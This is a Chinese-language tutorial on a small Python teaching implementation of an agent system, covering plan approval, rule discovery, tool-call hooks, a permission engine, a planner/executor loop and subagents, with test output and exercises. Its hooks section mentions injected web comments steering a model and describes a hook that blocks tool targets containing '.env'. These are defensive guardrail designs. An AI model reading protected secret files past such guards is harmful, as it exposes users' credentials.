只使用 Python 标准库（`dataclasses`、`pathlib`、`re`、`json`、`fnmatch`、`concurrent.futures`、`tempfile`、`unittest`），全包共 **1,307 行纯净可读代码**（`wc -l mini_antigravity/*.py`），同时兼容 Python 3.9+ 到 3.13+。

> **为什么死守“零第三方依赖”？** 很多教学项目一上来就要你建虚拟环境、装十几个 SDK、填 API Key、碰上版本冲突直接卡死在第一步。我们先把网络和模型厂商噪音彻底剥离，让你用系统自带的 `python3` 在 0.02 秒内看到每一个架构不变量的真实行为。

---

### Stage 1：Artifacts 透明协作层（`artifacts.py`）
**没有这一层会怎么翻车？** 想象你请装修队改水电，工人一声不吭直接砸墙，三天后甩你一句“改好了”。你既不知道他原本打算动哪面墙，也没法验收是不是真按标准做的。`ArtifactStore` 就是那张贴在墙上的**施工图纸 + 进度勾销板 + 竣工验收单**。

**核心不变量**：施工前计划必须过审批门（未批准直接抛 `FeedbackGateError`）；任务推进时实时同步 `implementation_plan.md` 里的复选框状态（`[ ]` / `[/]` / `[x]` / `[!]`）；收尾生成唯一的 `walkthrough.md`。

```python
class ArtifactStore:
    def ensure_plan_approved(self) -> None:
        if self.require_plan_approval and not self.plan_approved:
            raise FeedbackGateError("Implementation plan requires approval before execution.")

    def update_step(self, step_id: str, status: ChecklistStatus, note: str = "") -> ChecklistItem:
        for item in self.checklist:
            if item.id == step_id:
                item.status = status
                if note:
                    item.note = note
                self._sync_checklist_in_plan()
                return item
        raise KeyError(f"Unknown checklist step: {step_id}")
```

---

### Stage 2：5 层发现与渐进披露（`customizations.py`）
**没有这一层会怎么翻车？** 团队越做越大，仓库根目录、`~/.config`、个人笔记、符号链接目录里到处散落着规矩和 SOP。要是全一股脑塞进系统提示词，轻则同一条规则被加载两遍白烧钱，重则上万字的手册直接挤爆上下文窗口，让模型“看了后面忘了前面”。

**核心不变量**：
1. 按优先级 `repo_personal (1) < workspace (2) < user_config (3) < user_agents (4) < builtin (5)` 扫描，数字越小越优先。
2. 从工作区目录逐级向上回溯直到 `.git` 或 `.jj`，绝不越界也不下钻子目录。
3. 所有规则与技能先用 `Path.resolve()` 归一化真实路径去重，杜绝软链接双倍加载。
4. **Rules 累加合并，Skills 按优先级单胜出**；`.agents/rules/*.md` 缺少合法 `trigger` 时静默丢弃。
5. **渐进披露硬保障**：在 `build_prompt_context()` 里，除非 `activated_skills` 显式点名，`SKILL.md` 正文**绝不进入上下文**；`always_on` 规则超额时自动降级为轻量指针（`reason="budget_demoted"`）。

```python
skill_index = [
    {"name": sk.name, "tier": sk.tier, "description": sk.description, "path": str(sk.path)}
    for sk in sorted(self.skills.values(), key=lambda x: x.name)
]
loaded_skill_bodies = {
    name: self.skills[name].body
    for name in sorted(activated)
    if name in self.skills
}
```

---

### Stage 3：Hooks 拦截与权限引擎（`hooks_policy.py`）
**没有这一层会怎么翻车？** 光在 Prompt 里苦口婆心写“请千万不要读取 `.env`，千万不要删库”，就像在银行金库门口只贴一张“请自觉遵守”的 A4 纸——模型一旦被网页注释或错误日志带偏，一句道歉都挽回不了事故。必须靠确定性 Python 代码把安检门焊死在工具调用前。

**核心不变量**：
- `HookRegistry` 用正则 `matcher` 匹配工具名，在工具调用前执行 `PreToolUse`（任一返回 `allowed=False` 立刻阻断），调用后执行 `PostToolUse` 并落审计日志。
- `PermissionEngine` 解析 `action(target)` 表达，严格执行 **`Deny > Ask > Allow`** 裁决，并实现两条隐含铁律：
  - `deny read_file(/path)` → 自动隐含 `deny write_file(/path)`
  - `allow write_file(/path)` → 自动隐含 `allow read_file(/path)`

```python
# Strict precedence: Deny > Ask > Allow
for level in ("deny", "ask", "allow"):
    for r in matches:
        if r.decision == level:
            return PolicyOutcome(decision=level, matched_rule=r, reason=r.reason or f"Matched {level}: {r.action}({r.target})")
```

---

### Stage 4：双模型 Orchestrator 状态机（`orchestrator.py`）
**没有这一层会怎么翻车？** 单靠一个慢吞吞的旗舰模型逐行跑 `grep`、跑测试、修小拼写，又贵又卡；反过来全交给快模型，遇到接口设计变更或连错两次就会在同一条死胡同里原地打转。双模型状态机把“定战略和遇阻救火”交给 Planner，把“按步骤施工”交给 Executor，两者各干最擅长的活。

**核心不变量**：Planner 负责首轮规划与异常重规划，Executor 按步骤依次经过 **Permission Gate → PreToolUse Hook → Tool Execute → PostToolUse Audit**。只要命中以下任意一种摩擦，立刻通过统一的 `_apply_replan()` 交回 Planner 修订计划并同步更新 `implementation_plan.md` 清单：
1. 权限策略拒绝或需要询问（`pol.decision != "allow"`）
2. `PreToolUse` Hook 拦截（`not pre.allowed`）
3. 连续执行失败达到阈值（默认 `max_consecutive_failures=2`）
4. 定期进度复核点（`review_interval`）

> **开发时踩出的两个真实小 Bug（超有教学价值！）**：
> - **Bug 1**：初版 Hook 拦截重规划分支漏调用了 `artifacts.write_implementation_plan()`，导致新步骤 `S2b` 更新清单时触发 `KeyError`。抽出统一的 `_apply_replan()` 之后彻底消除重复与不一致！
> - **Bug 2**：`cli.py --demo` 初版里 Planner 把被拦的 `/repo/.env` 改成了 `/repo/.env.example`，结果 Hook 用 `".env" in target` 匹配时**又把它正确地拦住了**！最后改成 `/repo/config.example.toml` 才顺利通过——这刚好用实战证明了：确定性 Hook 真的能拦住意料之外的子串泄露！

---

### Stage 5：并发 Workflows、隔离子代理与 Swarm 看板（`workflow.py`）
**没有这一层会怎么翻车？** 如果要并行审查 20 个文件，把 20 次读盘日志全堆进同一个主对话，很快就会上下文串扰、注意力坍塌；如果几个不同角色靠私聊传话，谁漏看了一条消息就会各自写出一套互相冲突的代码。`parallel()` 负责保序扇出，`SubagentRunner` 负责隔离上下文，`SwarmBoard` 负责用公共看板与 `@提及` 有序协作。

**核心不变量**：
- `parallel(items, fn)`：用 `ThreadPoolExecutor` 并发扇出，严格按原始 `items` 顺序返回结果。
- `pipeline(items, fn)`：顺序逐阶段执行。
- `SubagentRunner`：每次派发都传入全新的空列表 `clean_context = []` 保障上下文隔离，并强制检查 `depth <= 10`（超限抛 `MaxNestingDepthError`）。
- `SwarmBoard`：解析消息中的 `@name` 或 `@all`，自动投递收件箱并把处于 `waiting` 的成员唤醒为 `active`；而对已 `killed` 的成员绝不投递也不复活。

---

### Stage 6：一键运行测试与零 API Key 端到端 Demo

进入 `03-antigravity/` 目录，敲这一行命令就能亲眼验证全部 13 项行为契约与端到端演示：

```bash
cd 03-antigravity
python3 -m unittest discover -s tests -v
python3 -m mini_antigravity.cli --demo
```

**实测输出（100% 真实运行日志）**：

```text
test_01_five_tier_precedence_override ... ok
test_02_resolved_path_deduplication_via_symlink ... ok
test_03_progressive_disclosure_skill_body_lazy_loaded ... ok
test_04_rules_always_on_vs_model_decision_glob_manual ... ok
test_05_rules_budget_demotes_overflow_to_pointer ... ok
test_06_dual_model_orchestrator_replan_on_two_failures ... ok
test_07_hook_pre_tool_blocking_and_post_tool_auditing ... ok
test_08_permission_engine_precedence_and_implicit_rules ... ok
test_09_artifact_store_approval_gate_and_checklist_sync ... ok
test_10_parallel_preserves_order_and_pipeline_runs_sequentially ... ok
test_11_subagent_context_isolation_and_depth_limit ... ok
test_12_swarm_board_mentions_auto_wake_and_kill ... ok
test_13_cli_demo_end_to_end ... ok

Ran 13 tests in 0.019s
OK
```

`--demo` 实际输出：

```text
=== Mini-Antigravity Zero-API-Key Demo ===
[1] Discovery: 2 rules, 3 skills (winning verify-checkout tier=workspace)
    Progressive disclosure before activation: loaded_skill_bodies=[]
[2] Plan artifact written & approved: implementation_plan.md (4 steps)
[3] Orchestrator finished: completed=True, plan_versions=2, handbacks=2
[4] Dynamic workflow parallel=3 reviews, pipeline=['unit: PASS', 'browser: PASS']
[5] SwarmBoard post #1 sent -> @verifier auto-woke to state='active'
[6] Walkthrough artifact created: walkthrough.md (720 bytes)
```

---

## 三、13 项契约测试与官方公开不变量对照表

为了让你看清楚 `tests/test_mini_antigravity.py` 绝不是凑数的“打印断言”，下表逐项列出每一条测试到底焊死了官方公开文档里的哪一条架构契约：

| 测试用例 | 锁死的核心架构契约 | 对应模块 |
| --- | --- | --- |
| `test_01` | 同名技能严格按 5 层优先级覆盖（个人仓目录 → 工作区 → 全局 → 跨工具 → 内置） | `customizations.py` |
| `test_02` | 通过符号链接重复挂载同一规则文件时，按 `realpath` 去重只加载一次 | `customizations.py` |
| `test_03` | 渐进披露底线：技能未激活前，正文绝不混入 Prompt 上下文 | `customizations.py` |
| `test_04` | Rules 四种 `trigger` 按各自条件触发，非法驼峰 `trigger` 静默丢弃 | `customizations.py` |
| `test_05` | 规则预算溢出时，超额规则自动降级为轻量指针（`budget_demoted`） | `customizations.py` |
| `test_06` | 双模型 Orchestrator 连续验证失败 2 次时自动回交 Planner 修订重规划 | `orchestrator.py` |
| `test_07` | `PreToolUse` Hook 可确定性阻断高危调用，`PostToolUse` 完整留存审计日志 | `hooks_policy.py` |
| `test_08` | 权限引擎严格执行 `Deny > Ask > Allow` 与两条隐含读写推导规则 | `hooks_policy.py` |
| `test_09` | 未批准的 `implementation_plan.md` 强制拦截执行，清单状态变更实时回写 | `artifacts.py` |
| `test_10` | `parallel()` 并发扇出严格保持原顺序，`pipeline()` 按阶段串行推进 | `workflow.py` |
| `test_11` | 子代理每次获得干净空上下文，嵌套深度超过 10 层立刻抛出保护异常 | `workflow.py` |
| `test_12` | `SwarmBoard` 通过 `@提及` 自动唤醒 `waiting` 成员，屏蔽 `killed` 成员 | `workflow.py` |
| `test_13` | `cli.py --demo` 零依赖零密钥端到端串通全部六大模块并产出竣工报告 | `cli.py` |

## 四、3 道动手改造练习（带验收标准）

读完代码不算真学会，试着自己动手改三处小功能。每一道练习都遵循经典的**“先写一个失败测试 → 再补实现变绿”**节奏：

### 练习 1：给 `customizations.py` 增加 `exclude` 技能黑名单
- **改造目标**：假设团队仓库里有 5 个共享技能，但某位同学本地想临时屏蔽某个过期技能（比如 `legacy-deploy`）。请给 `DiscoveryEngine.discover()` 新增可选参数 `exclude_skills: Optional[Iterable[str]] = None`，命中黑名单的技能既不进入 `skill_index`，也不能被 `activated_skills` 载入正文。
- **起点提示**：打开 `mini_antigravity/customizations.py`，在完成 5 层优先级覆盖去重之后、生成 `skill_index` 之前过滤即可。
- **验收标准**：
  1. 在 `tests/test_mini_antigravity.py` 新增 `test_14_exclude_skills_filters_index_and_body`。
  2. 断言 `legacy-deploy` 不在 `ctx["skill_index"]` 中，且即使传入 `activated_skills=["legacy-deploy"]`，它也不出现在 `ctx["loaded_skill_bodies"]` 中。
  3. 原有 13 项测试全部保持 `OK`。

### 练习 2：给 `PermissionEngine` 增加 `read_url` 域名通配匹配与 `deny` 优先级测试
- **改造目标**：目前策略引擎主要验证了 `read_file` / `write_file` 的隐含读写规则。请扩展一段 URL 策略检查场景：放行 `read_url(https://docs.example.com/*)`，同时拒绝 `read_url(https://docs.example.com/internal/*)`，验证 `Deny > Allow` 在网络规则上同样稳如磐石。
- **起点提示**：检查 `mini_antigravity/hooks_policy.py` 中的 `fnmatch` 匹配逻辑，确认带通配符的 URL 路径是否能正确命中多条规则并按 `deny → ask → allow` 排序裁决。
- **验收标准**：
  1. 新增 `test_15_url_wildcard_deny_overrides_allow`。
  2. 断言访问 `https://docs.example.com/api` 返回 `allow`，访问 `https://docs.example.com/internal/keys` 返回 `deny` 且 `matched_rule.decision == "deny"`。
  3. 明确验证即便把 `allow` 规则写在 `deny` 规则**后面**，裁决结果依然是 `deny`。

### 练习 3：给 `SwarmBoard` 增加 `wake_count` 唤醒计数与闲置统计
- **改造目标**：为了直观验证 Swarm 模式下“无事休眠不烧 Token，被 `@mention` 才按需唤醒”，请给 `SwarmBoard` 成员记录 `wake_count: int = 0` 字段：每当成员从 `waiting` 状态被自动唤醒为 `active` 时自增 1；已经处于 `active` 或已被 `killed` 的成员绝不重复计数。
- **起点提示**：打开 `mini_antigravity/workflow.py`，在 `SwarmBoard.post()` 投递消息并切换成员状态的那几行加上计数与只读查询方法 `stats()`。
- **验收标准**：
  1. 新增 `test_16_swarm_board_tracks_wake_count_without_double_counting`。
  2. 断言对 `waiting` 状态的 `@verifier` 连续发两条消息后，它的 `wake_count` 为 `1`（因为第二条消息到来时它已经是 `active`）；若手动把它重置回 `waiting` 再发一条，`wake_count` 变成 `2`。
  3. 对 `killed` 状态的成员发 `@dead_agent`，断言其收件箱仍为空且 `wake_count == 0`。

---

## 五、怎么把 `mini_antigravity/` 升级成你自己的真实项目？

有了这套经过测试焊死的骨架，只需做 4 处替换就能接入生产模型与真实工具：
1. **接真实模型**：把 `planner` 和 `executor` 回调函数换成 Gemini / OpenAI / Anthropic API 调用（支持结构化 JSON 输出校验 `Plan`）。
2. **接真实工具与沙箱**：在 `executor` 内把 `read_file` / `write_file` / `run_command` 接到受 OS 沙箱（如 `sandbox-exec` / Linux bubblewrap / Docker）包裹的真实执行器。
3. **接真实 Manifest 解析**：在 `customizations.py` 补充 `skills.json` / `rules.json` 的 `inherits`、`entries`、`include_only`、`exclude` 支持。
4. **接可观测性**：把 `orch.trace` 与 `hooks.audit_log` 接到 OpenTelemetry `TracerProvider`，顺便加上分轨迹 Token 统计。

---

## 六、公开文档与代码锚点

- `Mini-Antigravity` 源码目录：[03-antigravity/mini_antigravity](https://github.com/lihan0421/agent-architecture-lab/tree/main/03-antigravity/mini_antigravity)
- 13 项行为契约测试：[test_mini_antigravity.py](https://github.com/lihan0421/agent-architecture-lab/blob/main/03-antigravity/tests/test_mini_antigravity.py)
- 官方开源 Python SDK 参考：[google-antigravity/antigravity-sdk-python](https://github.com/google-antigravity/antigravity-sdk-python)

---

## 七、常见问答（FAQ）

**Q1：为什么 `mini_antigravity` 不直接接大模型 API？**
为了让任何人 `git clone` 下来零配置、零花费、零网络依赖，0.02 秒内就能跑通并验证全部核心架构不变量。确定性契约测试远比“每次花几分钱看模型随机输出”更适合学习架构本质。

**Q2：`test_06` 为什么只模拟“连续失败 2 次”就触发重规划？**
因为公开官方文档明确写着 Orchestrator 的核心回交规则之一就是“*If verification fails twice... control returns to the planner to repair the plan*”。我们直接把这条公开行为做成了可回归验证的单元契约。

**Q3：这套代码能直接用在 Windows / Linux / macOS 上吗？**
可以！全包只用标准库，`pathlib.Path` 自动处理路径分隔符，且我们兼容 Python 3.9+ 类型注解写法，三端开箱即跑。

---

## 八、直接抄作业检查单

- [ ] 跑通 `python3 -m unittest discover -s tests -v`，确认 13/13 全部绿色。
- [ ] 跑通 `python3 -m mini_antigravity.cli --demo`，对照第 1～9 章的图解逐行验证输出。
- [ ] 挑一个你最关心的扩展点（如 `skills.json` Manifest 解析或 OpenTelemetry Span 输出），给 `test_mini_antigravity.py` 先写一个失败测试，再实现代码变绿！
